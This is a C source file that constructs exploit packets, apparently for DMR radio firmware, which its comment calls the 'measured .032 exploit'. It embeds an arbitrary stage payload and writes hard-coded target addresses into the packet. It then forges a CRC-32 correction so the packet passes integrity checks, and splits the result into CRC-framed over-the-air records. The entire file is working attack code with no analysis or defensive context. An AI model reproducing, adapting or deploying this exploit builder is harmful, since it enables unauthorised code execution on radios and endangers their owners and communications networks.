/* Firmware-independent packet construction for the measured .032 exploit.
 * No allocation, RF operations, firmware calls, or flash writes. */
#include <stdint.h>
#include "dmr_crc_basis.h"
static void le32(uint8_t *p,uint32_t v){for(unsigned i=0;i<4;i++)p[i]=(uint8_t)(v>>(8*i));}
static uint32_t crc32(const uint8_t *p,unsigned n){
 uint32_t c=0;for(unsigned i=0;i<n;i++){c^=(uint32_t)p[i^1]<<24;for(unsigned j=0;j<8;j++)c=(c<<1)^((c&0x80000000u)?0x04c11db7u:0);}return c;
}
int persistent_packet(uint8_t p[830],const uint8_t *stage,unsigned n){
 static const uint8_t head[9]={0,0,0,0,0x12,0x27,0x7e,0x27,0x7e};
 if(n>742)return -1;
 for(unsigned i=0;i<830;i++)p[i]=0;
 for(unsigned i=0;i<9;i++)p[i]=head[i];
 for(unsigned i=0;i<n;i++)p[18+i]=stage[i];
 le32(p+810,0x423fc - 0x3c02e - 10);le32(p+820,0x3c040);
 uint32_t c=crc32(p,826),fix=0;
 for(unsigned i=0;i<32;i++)if(c&(1u<<i))fix^=persistent_crc_basis[i];
 le32(p+760,fix);
 return crc32(p,826)!=0?-2:0;
}
static uint16_t crc16(const uint8_t *p,unsigned n){
 uint16_t c=0;for(unsigned i=0;i<n;i++){c^=(uint16_t)p[i]<<8;for(unsigned j=0;j<8;j++)c=(uint16_t)((c<<1)^((c&0x8000)?0x1021:0));}return c^0x3333;
}
static unsigned crc9bit(unsigned c,unsigned b){unsigned x=((c>>8)^b)&1;return ((c<<1)&0x1ff)^(x?0x59:0);}
int persistent_record(const uint8_t p[830],unsigned seq,unsigned index,uint8_t out[12]){
 if(index>83||seq>7)return -1;
 if(!index){
  static const uint8_t h[10]={0x43,0x30,0,0,123,0x12,0xd6,0x87,0xd3,0};
  for(unsigned i=0;i<10;i++)out[i]=h[i];out[9]=(uint8_t)(seq<<4);
  unsigned c=crc16(out,10);out[10]=(uint8_t)(c>>8);out[11]=(uint8_t)c;return 6;
 }
 unsigned serial=index-1,c=0;const uint8_t *d=p+serial*10;
 for(unsigned i=0;i<10;i++){out[i+2]=d[i];for(int bit=7;bit>=0;bit--)c=crc9bit(c,d[i]>>bit);}
 for(int bit=6;bit>=0;bit--)c=crc9bit(c,serial>>bit);
 c^=0x10f;out[0]=(uint8_t)((serial<<1)|(c>>8));out[1]=(uint8_t)c;return 7;
}
